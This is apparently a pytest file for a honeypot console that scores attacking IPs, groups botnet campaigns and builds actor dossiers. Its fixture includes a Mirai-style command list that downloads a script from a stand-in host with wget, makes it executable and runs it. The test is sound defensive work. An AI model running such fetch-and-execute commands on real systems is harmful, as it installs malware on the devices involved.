"""Actors: offender score, grouping, dossier, and the web endpoints."""

import asyncio
import json

from aiohttp.test_utils import TestClient, TestServer
from test_console_v2 import make_web

from flensburg.console.actors import Actors, score, score_parts
from flensburg.console.correlate import Analysis, Correlator

T = 1_800_000_000.0
BOT = ["enable", "system", "shell", "sh", "cd /tmp || cd /var/run", "wget http://192.0.2.99/b.sh",
       "chmod 777 b.sh", "sh b.sh"]


def feed(corr, ip, t, k="syn", **extra):
    e = {"ip": ip, "t": t, "k": k, "a": "vps", "dp": extra.pop("dp", 23), "d": extra.pop("d", {}),
         "g": {"cc": "NL", "asn": extra.pop("asn", 64500), "org": "EXAMPLE"}}
    e.update(extra)
    corr.observe(e, t)


def world():
    corr = Correlator(10 ** 9)
    # A botnet: three addresses, same commands, logins and a download.
    for i in range(3):
        ip = f"198.51.100.{i}"
        for j in range(5):
            feed(corr, ip, T + i * 60 + j, dp=23 + j)
        feed(corr, ip, T + i * 60 + 10, k="session", d={"commands": BOT},
             tg=["activity:login", "activity:shell", "activity:dropper", "family:mirai"],
             cr=[["telnet", "root", f"pw{i}"]])
    # A research scanner: many ports, nothing aggressive.
    for p in range(200):
        feed(corr, "192.0.2.10", T + p, dp=p + 1, asn=64501, rs="censys",
             tg=["actor:censys"])
    # A lone exploit.
    feed(corr, "203.0.113.5", T + 5, k="payload", dp=37215, tg=["exploit:huawei-hg532"])
    return corr


def test_score_ranks_harm_over_volume():
    corr = world()
    bot = corr.sources["198.51.100.0"]
    scanner = corr.sources["192.0.2.10"]
    parts = score_parts(bot)
    assert parts["bot family"] == 8 and parts["shell and downloads"] == 16
    assert score(bot) > score(scanner)
    assert score(bot, days=10) > score(bot)
    assert score(scanner) < 5  # a fifth of it: a declared scanner that only looked


def test_rankings():
    corr = world()
    actors = Actors(corr)
    rows = actors.by_source(0, {}, 10, now=T + 1000)
    assert rows[0]["kind"] == "ip" and rows[0]["verdict"] == "malicious"
    assert "T1110.001" in rows[0]["techniques"]
    orgs = actors.by_org(0, {}, now=T + 1000)
    names = {r["name"] for r in orgs}
    assert "censys (research scanner)" in names and "AS64500 EXAMPLE" in names
    groups = Analysis.group_campaigns(actors.campaign_input(0, T + 1000), 1)
    camps = actors.by_campaign(groups, {})
    assert camps and camps[0]["ips"] == 3 and camps[0]["kind"] == "campaign"


def test_dossier():
    corr = world()
    d = Actors(corr).dossier(["198.51.100.0", "198.51.100.1", "198.51.100.2", "10.9.9.9"],
                             {"198.51.100.0": 4})
    assert d["ips"] == 3 and d["verdict"] == "malicious"
    assert d["credentials_total"] == 3 and d["members"][0]["ip"] == "198.51.100.0"
    tactics = [t["tactic"] for t in d["techniques"]]
    assert tactics == sorted(tactics, key=lambda x: [
        "Reconnaissance", "Resource Development", "Initial Access", "Execution", "Persistence",
        "Defense Evasion", "Credential Access", "Discovery", "Command and Control",
        "Impact"].index(x))
    assert any(p["kind"] == "commands" and p["members"] == 3 for p in d["patterns"])
    assert d["hours"] and dict(d["score_parts"])["bot family"] == 24
    assert Actors(corr).dossier(["10.9.9.9"], {}) is None


def test_endpoints(tmp_path):
    corr = world()
    hub, web = make_web(tmp_path, correlator=corr)

    async def run():
        async with TestClient(TestServer(web.app())) as client:
            r = await client.get("/api/actors?by=campaign&w=0")
            assert r.status == 200
            body = await r.json()
            assert body["rows"][0]["ips"] == 3
            r = await client.get("/api/actors?by=nope")
            assert r.status == 400
            ips = ",".join(body["rows"][0]["members"])
            r = await client.get(f"/api/actors/dossier?w=0&ips={ips}")
            assert r.status == 200 and (await r.json())["ips"] == 3
            r = await client.get("/api/actors/dossier?ips=not-an-ip")
            assert r.status == 400
    asyncio.run(run())
    json.dumps(Actors(corr).by_source(0, {}, 5, now=T))


def test_actors_respect_filters():
    from flensburg.console.actors import source_matches
    from flensburg.console.filters import Filters
    corr = world()
    actors = Actors(corr)
    # Only the botnet /24.
    f = Filters.from_query({"src": "198.51.100.0/24", "w": "0"})
    ips = {r["name"] for r in actors.by_source(0, {}, 20, now=T + 1000, filters=f)}
    assert ips and all(ip.startswith("198.51.100.") for ip in ips)
    # Research-only drops the botnet, keeps the scanner.
    f = Filters.from_query({"rs": "only", "w": "0"})
    rows = actors.by_source(0, {}, 20, now=T + 1000, filters=f)
    assert [r["name"] for r in rows] == ["192.0.2.10"]
    # Verdict filter.
    f = Filters.from_query({"vd": "malicious", "w": "0"})
    rows = actors.by_source(0, {}, 20, now=T + 1000, filters=f)
    assert rows and all(r["verdict"] == "malicious" for r in rows)
    # A country that matches nothing.
    f = Filters.from_query({"cc": "JP", "w": "0"})
    assert actors.by_source(0, {}, 20, now=T + 1000, filters=f) == []
    # by_org honours it too.
    f = Filters.from_query({"rs": "only", "w": "0"})
    orgs = {r["name"] for r in actors.by_org(0, {}, now=T + 1000, filters=f)}
    assert orgs == {"censys (research scanner)"}
    # The helper directly.
    assert source_matches(Filters.from_query({"minn": "100"}), corr.sources["192.0.2.10"])
    assert not source_matches(Filters.from_query({"minn": "100"}), corr.sources["203.0.113.5"])


def test_shared_vnc_password_ties_a_campaign():
    # Two VNC sources that share nothing but a recovered, uncommon password: that one
    # shared secret is enough to group them, and it shows in the dossier as the proof.
    corr = Correlator(10 ** 9)
    for i in range(2):
        ip = f"203.0.113.{i}"
        feed(corr, ip, T + i, k="decoy", dp=5900, d={"module": "vnc"}, cr=[["vnc", None, None]])
        assert corr.record_vnc_password(ip, "Str0ng!Pass", T + i + 1)
    actors = Actors(corr)
    groups = Analysis.group_campaigns(actors.campaign_input(0, T + 1000), 1)
    camps = actors.by_campaign(groups, {})
    assert camps and camps[0]["ips"] == 2
    d = actors.dossier(["203.0.113.0", "203.0.113.1"], {})
    assert d["shared_credentials"]
    pw, members = d["shared_credentials"][0][1], d["shared_credentials"][0][2]
    assert pw == "Str0ng!Pass" and members == 2
